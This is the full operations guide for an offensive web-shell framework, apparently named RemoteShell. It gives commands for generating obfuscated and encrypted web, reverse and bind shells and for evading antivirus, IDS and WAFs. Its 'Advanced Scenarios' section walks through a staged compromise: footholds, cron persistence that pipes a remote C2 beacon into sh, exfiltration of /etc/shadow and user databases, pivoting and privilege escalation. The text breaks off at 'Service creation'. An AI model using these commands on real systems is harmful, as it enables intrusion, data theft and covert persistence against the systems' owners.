# RemoteShell Operations Guide

Complete operational reference for all RemoteShell commands, scenarios, and workflows.

## Table of Contents

- [Shell Generation Operations](#shell-generation-operations)
- [Connection Operations](#connection-operations)
- [File Operations](#file-operations)
- [System Operations](#system-operations)
- [Network Operations](#network-operations)
- [SQL Operations](#sql-operations)
- [Audit Operations](#audit-operations)
- [Encryption Operations](#encryption-operations)
- [Advanced Scenarios](#advanced-scenarios)
- [Troubleshooting Operations](#troubleshooting-operations)

---

## Shell Generation Operations

### Basic Shell Generation

**Scenario: Generate a simple PHP web shell**
```bash
python3 generate_multi.py --language php --type web --output shell.php
```
- What it does: Creates basic PHP web shell for HTTP parameter execution
- When to use: Testing, development, basic deployments
- Parameters accepted: `cmd` (command to execute)

**Scenario: Generate shell for specific language**
```bash
# PHP shell
python3 generate_multi.py -l php -t web -o shell.php

# ASP.NET shell
python3 generate_multi.py -l aspx -t web -o shell.aspx

# JSP shell
python3 generate_multi.py -l jsp -t web -o shell.jsp

# Python shell
python3 generate_multi.py -l python -t web -o shell.py

# Node.js shell
python3 generate_multi.py -l nodejs -t web -o shell.js

# Ruby shell
python3 generate_multi.py -l ruby -t web -o shell.rb

# Bash reverse shell
python3 generate_multi.py -l bash -t reverse -o shell.sh --lhost 10.0.0.1 --lport 4444

# Perl shell
python3 generate_multi.py -l perl -t web -o shell.pl

# PowerShell shell
python3 generate_multi.py -l powershell -t web -o shell.ps1

# C bind shell
python3 generate_multi.py -l c -t bind -o shell.c --lport 4444

# Go reverse shell
python3 generate_multi.py -l go -t reverse -o shell.go --lhost 10.0.0.1 --lport 4444
```

### Shell Types by Scenario

**Web Shell (HTTP-based)**
```bash
python3 generate_multi.py -l php -t web -o web.php
```
- What: Receives commands via HTTP GET/POST
- When: Web server access, browser-based control
- Access: `http://target/web.php?cmd=whoami`
- Use case: File uploads, web application testing

**Reverse Shell (Callback)**
```bash
python3 generate_multi.py -l bash -t reverse -o rev.sh --lhost 192.168.1.100 --lport 4444
```
- What: Connects back to attacker's listener
- When: Firewall bypass, NAT traversal
- Requires: Listener on attacker machine (`nc -lvnp 4444`)
- Use case: Restricted outbound, firewall evasion

**Bind Shell (Listening)**
```bash
python3 generate_multi.py -l c -t bind -o bind.c --lport 5555
```
- What: Opens listening port on target
- When: Direct network access available
- Connection: `nc target_ip 5555`
- Use case: Internal network, direct access scenarios

**PTY Shell (Pseudo-Terminal)**
```bash
python3 generate_multi.py -l python -t pty -o pty.py
```
- What: Full interactive terminal with TTY
- When: Need interactive commands (vim, su, sudo)
- Features: Tab completion, signal handling, job control
- Use case: Full system control, interactive sessions

**Encrypted Shell**
```bash
python3 generate_multi.py -l php -t encrypted -o enc.php --password "SecurePass123"
```
- What: AES-256-GCM encrypted communication
- When: IDS/IPS evasion, secure channels
- Requires: Matching password on client
- Use case: Stealth operations, encrypted C2

**Module Shell (Extended Features)**
```bash
python3 generate_multi.py -l php -t module -o mod.php --modules file_ops,system_ops,network_ops
```
- What: Shell with extended operation modules
- When: Advanced file ops, SQL, network tasks
- Features: File upload/download, port scanning, SQL execution
- Use case: Post-exploitation, data exfiltration

### Obfuscation Levels

**Level 0: Plain (No obfuscation)**
```bash
python3 generate_multi.py -l php -t web -o plain.php --obfuscation 0
```
- What: Clear, readable code
- When: Testing, debugging, learning
- Detection: Easily detected by AV/IDS
- Use case: Development only

**Level 1: Variable Renaming**
```bash
python3 generate_multi.py -l php -t web -o obf1.php --obfuscation 1
```
- What: Randomized variable names
- When: Basic evasion needed
- Detection: Moderate AV evasion
- Example: `$cmd` → `$x7f2a`, `$result` → `$k9m3p`

**Level 2: String Encoding + Variable Randomization**
```bash
python3 generate_multi.py -l php -t web -o obf2.php --obfuscation 2
```
- What: Base64 strings + random variables
- When: Better AV evasion required
- Detection: Good signature evasion
- Example: `system` → `base64_decode('c3lzdGVt')`

**Level 3: Full Obfuscation**
```bash
python3 generate_multi.py -l php -t web -o obf3.php --obfuscation 3
```
- What: Multiple encoding layers + dead code + control flow
- When: Maximum stealth required
- Detection: Strong AV/IDS evasion
- Features: XOR encoding, dummy functions, randomized flow

### Encryption Options

**Generate encrypted shell with password**
```bash
python3 generate_multi.py -l php -t encrypted -o enc.php -p "MySecret123"
```
- Encryption: AES-256-GCM with PBKDF2 key derivation
- Key derivation: 100,000 iterations
- Authentication: Built-in message authentication
- Nonce: Random 12-byte nonce per message

**Generate encrypted shell with custom method**
```bash
# AES-GCM (recommended - authenticated)
python3 generate_multi.py -l php -t encrypted -o enc_gcm.php -p "pass" --encryption aes-gcm

# AES-CBC (legacy - no authentication)
python3 generate_multi.py -l php -t encrypted -o enc_cbc.php -p "pass" --encryption aes-cbc

# XOR (lightweight - weak security)
python3 generate_multi.py -l php -t encrypted -o enc_xor.php -p "pass" --encryption xor
```

### Custom Parameter Names

**Scenario: Evade WAF/IDS signature detection**
```bash
python3 generate_multi.py -l php -t web -o shell.php --param "q"
```
- Default: `cmd` parameter
- Custom: Any parameter name
- Access: `http://target/shell.php?q=whoami`
- Use case: Signature evasion, custom workflows

**Scenario: Multiple custom parameters**
```bash
python3 generate_multi.py -l php -t module -o shell.php --param "exec"
```
- Module parameter: `module` (module selection)
- Command parameter: Custom name
- Access: `http://target/shell.php?module=file_ops&exec=list /tmp`

---

## Connection Operations

### Basic Connection

**Scenario: Connect to web shell**
```bash
python3 remoteshell.py http://target.com/shell.php
```
- What: Establishes HTTP connection to web shell
- Default parameter: `cmd`
- Default method: POST
- Encoding: None (plain text)

**Scenario: Connect with custom parameter**
```bash
python3 remoteshell.py http://target.com/shell.php --param q
```
- Custom parameter: `q` instead of `cmd`
- Use case: Custom shells, WAF evasion

### Connection Methods

**GET Method**
```bash
python3 remoteshell.py http://target.com/shell.php -m GET
```
- When: POST blocked, simple commands
- Visible: Commands in URL/logs
- Limitation: URL length restrictions

**POST Method (default)**
```bash
python3 remoteshell.py http://target.com/shell.php -m POST
```
- When: Standard operations
- Hidden: Commands in request body
- Preferred: Most scenarios

**Custom Headers**
```bash
python3 remoteshell.py http://target.com/shell.php --header "X-Custom: value" --header "User-Agent: MyBot/1.0"
```
- What: Add custom HTTP headers
- When: Authentication, WAF bypass, custom protocols
- Multiple: Use `--header` multiple times

### Encoding Operations

**Base64 Encoding**
```bash
python3 remoteshell.py http://target.com/shell.php -e base64
```
- What: Base64 encode commands before sending
- When: WAF bypass, character restrictions
- Server: Must decode before execution
- Example: `whoami` → `d2hvYW1p`

**URL Encoding**
```bash
python3 remoteshell.py http://target.com/shell.php -e url
```
- What: URL-encode special characters
- When: Special chars in commands
- Example: `ls -la /tmp` → `ls%20-la%20%2Ftmp`

**Hex Encoding**
```bash
python3 remoteshell.py http://target.com/shell.php -e hex
```
- What: Hexadecimal encoding
- When: Binary data, special character evasion
- Example: `whoami` → `77686f616d69`

### Encrypted Connections

**Connect to encrypted shell**
```bash
python3 remoteshell.py http://target.com/enc.php --encryption aes-gcm --password "MySecret123"
```
- What: AES-256-GCM encrypted communication
- Requires: Matching password on shell
- Security: End-to-end encryption + authentication
- Use case: IDS evasion, secure channels

**Different encryption methods**
```bash
# AES-GCM (recommended)
python3 remoteshell.py http://target.com/enc.php --encryption aes-gcm -p "pass"

# AES-CBC (legacy)
python3 remoteshell.py http://target.com/enc.php --encryption aes-cbc -p "pass"

# XOR (lightweight)
python3 remoteshell.py http://target.com/enc.php --encryption xor -p "pass"
```

### Proxy Operations

**Connect through HTTP proxy**
```bash
python3 remoteshell.py http://target.com/shell.php --proxy http://proxy.corp.com:8080
```
- What: Route traffic through proxy
- When: Corporate networks, pivoting
- Supports: HTTP, HTTPS, SOCKS proxies

**Proxy with authentication**
```bash
python3 remoteshell.py http://target.com/shell.php --proxy http://user:pass@proxy.corp.com:8080
```

### Timeout and Retry

**Custom timeout**
```bash
python3 remoteshell.py http://target.com/shell.php --timeout 30
```
- What: Connection timeout in seconds
- Default: 10 seconds
- When: Slow networks, long-running commands

---

## File Operations

### File Listing

**List directory contents**
```
remoteshell> file_ops list /var/www/html
```
- What: List files and directories
- Output: Name, size, permissions, modified time
- Recursive: No (single level)

**List with filters**
```
remoteshell> file_ops list /tmp *.php
remoteshell> file_ops list /var/log access*
```
- Pattern: Glob patterns supported
- Use case: Find specific files

### File Reading

**Read entire file**
```
remoteshell> file_ops read /etc/passwd
```
- What: Display file contents
- Encoding: UTF-8 assumed
- Size limit: None (full file)

**Read specific lines**
```
remoteshell> file_ops read /var/log/apache2/access.log 1-100
```
- What: Read lines 1 through 100
- Use case: Large files, log analysis
- Format: `start-end` or `line_number`

**Read binary file**
```
remoteshell> file_ops read /usr/bin/ls --binary
```
- What: Read as binary (hex dump)
- Output: Hexadecimal representation
- Use case: Executables, images

### File Writing

**Write text to file**
```
remoteshell> file_ops write /tmp/test.txt "Hello World"
```
- What: Create/overwrite file with content
- Mode: Overwrite (not append)
- Permissions: Default server permissions

**Write multiple lines**
```
remoteshell> file_ops write /tmp/config.txt "line1\nline2\nline3"
```
- Newlines: Use `\n` for line breaks
- Escaping: Standard escape sequences supported

**Write from local file**
```
remoteshell> file_ops upload /local/file.txt /remote/path/file.txt
```
- What: Upload local file to remote
- Size limit: Based on server config
- Encoding: Binary-safe transfer

### File Upload/Download

**Upload file**
```
remoteshell> file_ops upload ./local.txt /var/www/html/remote.txt
```
- What: Transfer local file to remote server
- Method: Base64 chunked transfer
- Progress: Shows transfer status
- Verification: Size comparison

**Download file**
```
remoteshell> file_ops download /etc/passwd ./passwd.txt
```
- What: Transfer remote file to local system
- Method: Base64 chunked transfer
- Integrity: Automatic verification
- Overwrite: Prompts if local file exists

**Upload large file (chunked)**
```
remoteshell> file_ops upload ./large_file.zip /tmp/large.zip --chunk-size 1024
```
- Chunk size: Bytes per transfer
- Use case: Large files, slow connections
- Resume: Not supported (restart on failure)

### File Operations

**Delete file**
```
remoteshell> file_ops delete /tmp/unwanted.txt
```
- What: Remove file
- Confirmation: No confirmation prompt
- Permissions: Must have write access

**Copy file**
```
remoteshell> file_ops copy /source/file.txt /dest/file.txt
```
- What: Copy file to new location
- Overwrite: Yes (no prompt)
- Permissions: Preserved if possible

**Move/Rename file**
```
remoteshell> file_ops move /old/path/file.txt /new/path/file.txt
```
- What: Move or rename file
- Directories: Creates if not exist
- Atomic: System-dependent

**Create directory**
```
remoteshell> file_ops mkdir /var/www/html/uploads
```
- What: Create directory
- Recursive: Creates parent directories
- Permissions: Default umask

**Remove directory**
```
remoteshell> file_ops rmdir /tmp/old_folder
```
- What: Remove directory
- Recursive: Yes (removes contents)
- Warning: Permanent deletion

### File Search

**Find files by name**
```
remoteshell> file_ops find /var/www *.php
```
- What: Recursive file search
- Pattern: Glob or regex patterns
- Output: Full paths

**Find files by content**
```
remoteshell> file_ops grep "password" /var/www/html/*.php
```
- What: Search file contents
- Pattern: String or regex
- Output: File:line:content

### Permissions

**Change file permissions**
```
remoteshell> file_ops chmod /tmp/script.sh 755
```
- What: Modify file permissions
- Format: Octal (755) or symbolic (u+x)
- Recursive: Use `-R` flag

**Change ownership**
```
remoteshell> file_ops chown /var/www/html www-data:www-data
```
- What: Change file owner and group
- Format: `user:group`
- Requires: Root privileges usually

---

## System Operations

### System Information

**Get system info**
```
remoteshell> system_ops info
```
- What: OS, kernel, hostname, architecture
- Details: OS version, uptime, CPU info
- Use case: Reconnaissance, compatibility checks

**Check current user**
```
remoteshell> system_ops whoami
```
- What: Current username and UID
- Groups: Lists user groups
- Privileges: Shows if root/admin

**List environment variables**
```
remoteshell> system_ops env
```
- What: All environment variables
- Output: KEY=value format
- Use case: Find paths, credentials, config

**Get specific environment variable**
```
remoteshell> system_ops env PATH
```
- What: Value of specific variable
- Use case: Check paths, settings

### Process Management

**List processes**
```
remoteshell> system_ops ps
```
- What: All running processes
- Output: PID, user, CPU%, MEM%, command
- Sorted: By CPU usage

**Find specific process**
```
remoteshell> system_ops ps apache2
remoteshell> system_ops ps php-fpm
```
- What: Filter processes by name
- Pattern: Substring match
- Use case: Find service PIDs

**Kill process**
```
remoteshell> system_ops kill 1234
```
- What: Terminate process by PID
- Signal: SIGTERM (graceful)
- Requires: Appropriate permissions

**Kill process by name**
```
remoteshell> system_ops killall apache2
```
- What: Terminate all matching processes
- Signal: SIGTERM
- Warning: Kills all instances

**Force kill**
```
remoteshell> system_ops kill -9 1234
```
- Signal: SIGKILL (force)
- Use case: Unresponsive processes
- Warning: No cleanup, data loss possible

### Command Execution

**Run system command**
```
remoteshell> system_ops exec whoami
remoteshell> system_ops exec "ls -la /tmp"
```
- What: Execute arbitrary system command
- Shell: Uses system shell
- Output: STDOUT + STDERR

**Run with timeout**
```
remoteshell> system_ops exec "sleep 100" --timeout 5
```
- What: Kill command after timeout
- Default: 30 seconds
- Use case: Prevent hanging

**Background execution**
```
remoteshell> system_ops exec "long_running_task.sh" --background
```
- What: Run command in background
- Output: PID returned
- No output: Command output lost

### Service Management

**Check service status**
```
remoteshell> system_ops service apache2 status
```
- What: Service status (running/stopped)
- Output: PID, uptime, state
- Systems: systemd, sysvinit, service

**Start service**
```
remoteshell> system_ops service apache2 start
```
- What: Start system service
- Requires: Root/sudo privileges
- Output: Status and PID

**Stop service**
```
remoteshell> system_ops service apache2 stop
```
- What: Stop system service
- Graceful: Allows cleanup
- Requires: Privileges

**Restart service**
```
remoteshell> system_ops service apache2 restart
```
- What: Stop then start service
- Config: Reloads configuration
- Use case: Apply config changes

### User Management

**List users**
```
remoteshell> system_ops users
```
- What: All system users
- Source: /etc/passwd
- Output: Username, UID, home, shell

**List logged-in users**
```
remoteshell> system_ops who
```
- What: Currently logged-in users
- Details: TTY, login time, IP
- Real-time: Current sessions only

**Add user** (requires root)
```
remoteshell> system_ops useradd newuser
```
- What: Create new user account
- Password: Not set (use passwd)
- Home: Creates home directory

**Change password** (requires root or same user)
```
remoteshell> system_ops passwd username newpassword
```
- What: Set user password
- Hashing: System handles hashing
- Security: Use secure passwords

### System Monitoring

**Check disk usage**
```
remoteshell> system_ops df
```
- What: Filesystem disk space usage
- Output: Mounted filesystems, size, used, available
- Format: Human-readable (GB/MB)

**Check directory size**
```
remoteshell> system_ops du /var/www
```
- What: Directory size recursively
- Output: Total size in MB/GB
- Sorted: Largest first

**Check memory usage**
```
remoteshell> system_ops free
```
- What: RAM and swap usage
- Output: Total, used, free, cached
- Format: Human-readable

**Check system load**
```
remoteshell> system_ops uptime
```
- What: System uptime and load average
- Load: 1min, 5min, 15min averages
- Use case: Performance analysis

---

## Network Operations

### Network Scanning

**Port scan single host**
```
remoteshell> network_ops scan 192.168.1.100
```
- What: Scan common ports (top 100)
- Method: TCP connect scan
- Output: Open ports with service names
- Timeout: 1 second per port

**Port scan with port range**
```
remoteshell> network_ops scan 192.168.1.100 1-1000
```
- What: Scan ports 1-1000
- Range: Any valid port range
- Time: Depends on range size

**Scan specific ports**
```
remoteshell> network_ops scan 192.168.1.100 80,443,8080,3306
```
- What: Scan comma-separated port list
- Use case: Known services
- Fast: Only specified ports

**Subnet scan**
```
remoteshell> network_ops scan 192.168.1.0/24 --ports 80,443
```
- What: Scan entire subnet
- Hosts: All IPs in CIDR range
- Filter: Only specified ports
- Time: Can be slow for large subnets

### Service Detection

**Detect service on port**
```
remoteshell> network_ops service 192.168.1.100 80
```
- What: Identify service on port
- Method: Banner grabbing
- Output: Service name and version
- Protocols: HTTP, SSH, FTP, SMTP, etc.

**Detect all services**
```
remoteshell> network_ops service 192.168.1.100 --all
```
- What: Scan all common ports for services
- Output: Port, service, version
- Use case: Full service enumeration

### Network Information

**Get network interfaces**
```
remoteshell> network_ops ifconfig
```
- What: List all network interfaces
- Details: IP, MAC, status, MTU
- Systems: Linux, Unix, Windows

**Get routing table**
```
remoteshell> network_ops route
```
- What: Display routing table
- Output: Destination, gateway, interface
- Use case: Network topology mapping

**Get DNS configuration**
```
remoteshell> network_ops dns
```
- What: DNS servers configured
- Source: /etc/resolv.conf or registry
- Output: Nameserver IPs

**Resolve hostname**
```
remoteshell> network_ops resolve google.com
```
- What: DNS lookup for hostname
- Output: IP address(es)
- Type: A record query

**Reverse DNS lookup**
```
remoteshell> network_ops reverse 8.8.8.8
```
- What: Hostname from IP
- Output: PTR record
- Use case: Identity verification

### Network Connectivity

**Ping host**
```
remoteshell> network_ops ping 8.8.8.8
```
- What: ICMP echo request
- Count: 4 packets default
- Output: RTT, packet loss
- Use case: Connectivity test

**Ping with count**
```
remoteshell> network_ops ping 8.8.8.8 --count 10
```
- What: Send 10 ping packets
- Useful: Better statistics
- Time: Depends on count

**Traceroute**
```
remoteshell> network_ops traceroute google.com
```
- What: Trace route to host
- Output: Each hop with RTT
- Max hops: 30 default
- Use case: Path analysis

**Test port connectivity**
```
remoteshell> network_ops test 192.168.1.100 3306
```
- What: Test TCP connection to port
- Output: Success or failure
- Timeout: 5 seconds
- Use case: Firewall testing

### Network Sniffing

**Capture packets**
```
remoteshell> network_ops sniff eth0
```
- What: Capture network packets
- Interface: Specify network interface
- Requires: Root/admin privileges
- Output: Packet summary

**Capture with filter**
```
remoteshell> network_ops sniff eth0 --filter "port 80"
```
- What: Capture only HTTP traffic
- Filter: BPF (Berkeley Packet Filter) syntax
- Examples: `port 443`, `host 192.168.1.1`, `tcp`

**Capture to file**
```
remoteshell> network_ops sniff eth0 --output /tmp/capture.pcap --count 1000
```
- What: Save packets to PCAP file
- Count: Stop after N packets
- Analysis: Use Wireshark offline

### Network File Transfer

**Download file from URL**
```
remoteshell> network_ops download http://example.com/file.zip /tmp/file.zip
```
- What: HTTP download to remote server
- Methods: HTTP, HTTPS, FTP
- Resume: Not supported
- Use case: Download tools, updates

**Upload via HTTP POST**
```
remoteshell> network_ops upload /tmp/data.txt http://receiver.com/upload
```
- What: POST file to HTTP endpoint
- Method: multipart/form-data
- Use case: Data exfiltration

### ARP Operations

**List ARP cache**
```
remoteshell> network_ops arp
```
- What: Display ARP table
- Output: IP → MAC mappings
- Use case: Local network discovery

**Add ARP entry**
```
remoteshell> network_ops arp add 192.168.1.100 00:11:22:33:44:55
```
- What: Static ARP entry
- Requires: Root privileges
- Use case: ARP spoofing, static routing

---

## SQL Operations

### Database Connection

**Connect to MySQL/MariaDB**
```
remoteshell> sql_ops connect mysql://user:pass@localhost/dbname
```
- What: Establish MySQL connection
- Format: `mysql://user:password@host/database`
- Port: Default 3306
- Use case: Database operations

**Connect to PostgreSQL**
```
remoteshell> sql_ops connect postgresql://user:pass@localhost/dbname
```
- Format: `postgresql://user:password@host/database`
- Port: Default 5432

**Connect to SQLite**
```
remoteshell> sql_ops connect sqlite:///path/to/database.db
```
- What: File-based database
- No auth: No user/password needed
- Path: Absolute or relative

**Connect with custom port**
```
remoteshell> sql_ops connect mysql://user:pass@localhost:3307/dbname
```
- Port: Specify non-default port
- Use case: Multiple instances

### Query Execution

**Execute SELECT query**
```
remoteshell> sql_ops query "SELECT * FROM users"
```
- What: Run SELECT statement
- Output: Table format with headers
- Limit: No automatic limit (use LIMIT clause)

**Execute with parameters**
```
remoteshell> sql_ops query "SELECT * FROM users WHERE id = ?" 123
```
- What: Parameterized query
- Security: Prevents SQL injection
- Params: Space-separated after query

**Execute INSERT**
```
remoteshell> sql_ops query "INSERT INTO users (name, email) VALUES ('John', 'john@example.com')"
```
- What: Insert new record
- Output: Rows affected, last insert ID
- Transaction: Auto-commit

**Execute UPDATE**
```
remoteshell> sql_ops query "UPDATE users SET email = 'new@example.com' WHERE id = 1"
```
- What: Update existing records
- Output: Rows affected
- Warning: Use WHERE clause to avoid updating all

**Execute DELETE**
```
remoteshell> sql_ops query "DELETE FROM users WHERE id = 1"
```
- What: Delete records
- Output: Rows affected
- Warning: Permanent deletion

### Database Operations

**List databases**
```
remoteshell> sql_ops databases
```
- What: Show all databases
- MySQL: `SHOW DATABASES`
- PostgreSQL: `\l` equivalent
- Requires: Appropriate privileges

**List tables**
```
remoteshell> sql_ops tables
```
- What: Tables in current database
- MySQL: `SHOW TABLES`
- PostgreSQL: `\dt` equivalent
- Output: Table names

**Describe table structure**
```
remoteshell> sql_ops describe users
```
- What: Table schema (columns, types)
- Output: Column, type, null, key, default
- Use case: Schema discovery

**Create database**
```
remoteshell> sql_ops query "CREATE DATABASE newdb"
```
- What: Create new database
- Requires: CREATE privileges
- Charset: Default server charset

**Drop database**
```
remoteshell> sql_ops query "DROP DATABASE olddb"
```
- What: Delete database
- Warning: Permanent, deletes all tables
- Requires: DROP privileges

### Data Export/Import

**Export table to CSV**
```
remoteshell> sql_ops export users /tmp/users.csv
```
- What: Export table data to CSV
- Format: CSV with headers
- Use case: Data backup, transfer

**Export query results**
```
remoteshell> sql_ops export "SELECT * FROM users WHERE active=1" /tmp/active_users.csv
```
- What: Export query results
- Custom: Any SELECT query
- Use case: Filtered exports

**Import CSV to table**
```
remoteshell> sql_ops import /tmp/data.csv users
```
- What: Import CSV into table
- Headers: First row as column names
- Mode: INSERT (appends data)

**Backup database**
```
remoteshell> sql_ops backup dbname /tmp/backup.sql
```
- What: Full database dump
- Format: SQL statements
- Use case: Database migration, backup

**Restore database**
```
remoteshell> sql_ops restore /tmp/backup.sql dbname
```
- What: Execute SQL dump file
- Warning: May overwrite existing data
- Use case: Database restore

### User Management

**List database users**
```
remoteshell> sql_ops query "SELECT user, host FROM mysql.user"
```
- What: All database users (MySQL)
- PostgreSQL: `SELECT * FROM pg_user`
- Output: Username, host, privileges

**Create user**
```
remoteshell> sql_ops query "CREATE USER 'newuser'@'localhost' IDENTIFIED BY 'password'"
```
- What: Create database user
- MySQL: Shown above
- PostgreSQL: `CREATE USER newuser WITH PASSWORD 'password'`

**Grant privileges**
```
remoteshell> sql_ops query "GRANT ALL PRIVILEGES ON dbname.* TO 'user'@'localhost'"
```
- What: Grant permissions
- Privileges: ALL, SELECT, INSERT, UPDATE, DELETE, etc.
- Flush: `FLUSH PRIVILEGES` after

**Revoke privileges**
```
remoteshell> sql_ops query "REVOKE ALL PRIVILEGES ON dbname.* FROM 'user'@'localhost'"
```
- What: Remove permissions
- Use case: Security, user management

---

## Audit Operations

### Command History

**View command history**
```
remoteshell> audit_ops history
```
- What: All commands executed in session
- Output: Timestamp, command, status
- Storage: In-memory (session only)

**View last N commands**
```
remoteshell> audit_ops history 10
```
- What: Last 10 commands
- Use case: Recent activity review

**Export history**
```
remoteshell> audit_ops history --export /tmp/history.log
```
- What: Save history to file
- Format: Timestamp | Command | Status
- Use case: Audit trail, logging

### System Logs

**Read system log**
```
remoteshell> audit_ops syslog
```
- What: Recent system log entries
- Source: /var/log/syslog or /var/log/messages
- Lines: Last 100 by default

**Read specific log file**
```
remoteshell> audit_ops log /var/log/apache2/access.log
```
- What: Read any log file
- Lines: Last 100 default
- Use case: Service logs, error logs

**Read with line count**
```
remoteshell> audit_ops log /var/log/auth.log 500
```
- What: Last 500 lines
- Use case: Detailed analysis

**Search in logs**
```
remoteshell> audit_ops log /var/log/syslog --grep "error"
```
- What: Filter log entries
- Pattern: String or regex
- Use case: Error detection

### File Integrity

**Calculate file hash**
```
remoteshell> audit_ops hash /etc/passwd
```
- What: MD5, SHA1, SHA256 hashes
- Output: All three hash types
- Use case: File verification, integrity

**Calculate hash of directory**
```
remoteshell> audit_ops hash /var/www/html --recursive
```
- What: Hash all files recursively
- Output: File path + hashes
- Use case: Directory integrity check

**Compare file hashes**
```
remoteshell> audit_ops verify /etc/passwd expected_hash
```
- What: Compare against known hash
- Output: Match or mismatch
- Use case: Tampering detection

### Change Detection

**Monitor file changes**
```
remoteshell> audit_ops monitor /etc/passwd
```
- What: Record current file state
- Checks: Size, mtime, hash
- Use case: Baseline creation

**Check for changes**
```
remoteshell> audit_ops check /etc/passwd
```
- What: Compare against baseline
- Output: Modified, unchanged, or new
- Use case: Intrusion detection

### Access Logs

**Parse web server logs**
```
remoteshell> audit_ops weblog /var/log/apache2/access.log
```
- What: Parse Apache/Nginx access logs
- Output: IP, timestamp, request, status, size
- Stats: Top IPs, URLs, status codes

**Filter by IP**
```
remoteshell> audit_ops weblog /var/log/apache2/access.log --ip 192.168.1.100
```
- What: Show requests from specific IP
- Use case: Track specific client

**Filter by status code**
```
remoteshell> audit_ops weblog /var/log/apache2/access.log --status 404
```
- What: Show only 404 errors
- Use case: Error analysis

### Authentication Logs

**View login attempts**
```
remoteshell> audit_ops auth
```
- What: Recent authentication attempts
- Source: /var/log/auth.log or secure
- Output: User, status, IP, timestamp

**View failed logins**
```
remoteshell> audit_ops auth --failed
```
- What: Only failed login attempts
- Use case: Brute force detection

**View successful logins**
```
remoteshell> audit_ops auth --success
```
- What: Successful authentications
- Use case: Access audit

### Evidence Collection

**Collect system info**
```
remoteshell> audit_ops collect /tmp/evidence
```
- What: Gather system information
- Collects: OS info, users, processes, network, logs
- Output: Directory with organized files
- Use case: Forensics, incident response

**Take snapshot**
```
remoteshell> audit_ops snapshot /tmp/snapshot_$(date +%Y%m%d)
```
- What: Full system state capture
- Includes: Files, logs, configs, running processes
- Size: Can be large
- Use case: Before major changes

---

## Encryption Operations

### Testing Encryption

**Test encryption without shell**
```bash
python3 -c "from lib.crypto_utils import _self_test; _self_test()"
```
- What: Test all encryption methods
- Tests: AES-GCM, AES-CBC, XOR, RSA
- Output: Success/failure for each
- Use case: Verify crypto library

### Encrypted Shell Setup

**Generate encrypted shell**
```bash
python3 generate_multi.py -l php -t encrypted -o enc.php -p "SecurePass123"
```
- Encryption: AES-256-GCM
- Password: Used for key derivation
- Nonce: Random per request
- Authentication: Built-in MAC

**Connect to encrypted shell**
```bash
python3 remoteshell.py http://target.com/enc.php --encryption aes-gcm -p "SecurePass123"
```
- Must match: Encryption method and password
- Traffic: Fully encrypted
- Detection: Harder for IDS/IPS

### Manual Encryption

**Encrypt string**
```python
from lib.crypto_utils import encrypt_aes_gcm
encrypted = encrypt_aes_gcm(b"secret data", "password")
print(encrypted)
```
- Output: `aes-gcm:nonce:ciphertext:tag`
- Format: Colon-separated components
- Use case: Manual encryption tasks

**Decrypt string**
```python
from lib.crypto_utils import decrypt_aes_gcm
decrypted = decrypt_aes_gcm("aes-gcm:nonce:ciphertext:tag", "password")
print(decrypted)
```
- Input: Encrypted string format
- Output: Original plaintext
- Error: Wrong password = decryption fails

### Key Derivation

**PBKDF2 key derivation**
```python
from lib.crypto_utils import derive_key
key = derive_key("password", b"salt", iterations=100000)
```
- Algorithm: PBKDF2-HMAC-SHA256
- Iterations: 100,000 (default)
- Output: 32-byte key
- Use case: Password-based encryption

---

## Advanced Scenarios

### Scenario: Multi-Stage Deployment

**Stage 1: Initial access (simple shell)**
```bash
python3 generate_multi.py -l php -t web -o stage1.php --obfuscation 1
```
- Deploy: Upload via vulnerable upload
- Access: Basic command execution
- Purpose: Establish foothold

**Stage 2: Upgrade to encrypted module shell**
```bash
# Generate advanced shell
python3 generate_multi.py -l php -t module -o stage2.php \
  --modules file_ops,system_ops,network_ops \
  --encryption aes-gcm -p "SecurePass123" \
  --obfuscation 3

# Upload via stage1
remoteshell> file_ops upload ./stage2.php /var/www/html/stage2.php

# Connect to stage2
python3 remoteshell.py http://target.com/stage2.php --encryption aes-gcm -p "SecurePass123"
```

**Stage 3: Establish persistence**
```
remoteshell> system_ops exec "echo '*/5 * * * * curl http://c2.com/beacon' | crontab -"
remoteshell> file_ops write /etc/cron.d/backup "@reboot /var/www/html/stage2.php"
```

### Scenario: Data Exfiltration

**Method 1: Direct download**
```
remoteshell> file_ops download /etc/passwd ./passwd.txt
remoteshell> file_ops download /var/www/config.php ./config.php
```

**Method 2: Archive and download**
```
remoteshell> system_ops exec "tar czf /tmp/data.tar.gz /var/www/html"
remoteshell> file_ops download /tmp/data.tar.gz ./exfil_data.tar.gz
remoteshell> system_ops exec "rm /tmp/data.tar.gz"
```

**Method 3: SQL data extraction**
```
remoteshell> sql_ops connect mysql://user:pass@localhost/dbname
remoteshell> sql_ops export users /tmp/users.csv
remoteshell> file_ops download /tmp/users.csv ./stolen_users.csv
```

**Method 4: Encrypted exfil**
```
remoteshell> system_ops exec "openssl enc -aes-256-cbc -in /etc/shadow -out /tmp/shadow.enc -k SecretKey"
remoteshell> file_ops download /tmp/shadow.enc ./shadow.enc
```

### Scenario: Network Pivoting

**Discover internal network**
```
remoteshell> network_ops ifconfig
remoteshell> network_ops route
remoteshell> network_ops scan 10.0.0.0/24 --ports 22,80,443,3389
```

**Port forward setup**
```
# SSH tunnel through compromised host
remoteshell> system_ops exec "ssh -L 0.0.0.0:8080:internal-server:80 user@internal-server -N -f"

# Access internal service
curl http://compromised-host:8080
```

**Proxy setup**
```
# SOCKS proxy
remoteshell> system_ops exec "ssh -D 0.0.0.0:1080 user@internal-server -N -f"

# Use proxy locally
python3 remoteshell.py http://internal-service/ --proxy socks5://compromised-host:1080
```

### Scenario: Privilege Escalation

**Enumerate for privesc**
```
remoteshell> system_ops whoami
remoteshell> system_ops exec "sudo -l"
remoteshell> file_ops list /etc/cron.d
remoteshell> system_ops exec "find / -perm -4000 2>/dev/null"
```

**SUID exploitation**
```
remoteshell> file_ops find / -perm -4000 -type f
remoteshell> system_ops exec "/usr/bin/vulnerable-suid"
```

**Kernel exploit**
```
remoteshell> system_ops info
remoteshell> file_ops upload ./exploit.c /tmp/exploit.c
remoteshell> system_ops exec "gcc /tmp/exploit.c -o /tmp/exploit"
remoteshell> system_ops exec "/tmp/exploit"
```

### Scenario: Persistence Mechanisms

**Cron job**
```
remoteshell> system_ops exec "crontab -l > /tmp/cron.bak"
remoteshell> system_ops exec "echo '*/10 * * * * curl http://c2.com/beacon.php | sh' >> /tmp/cron.bak"
remoteshell> system_ops exec "crontab /tmp/cron.bak"
```

**Service creation**
```
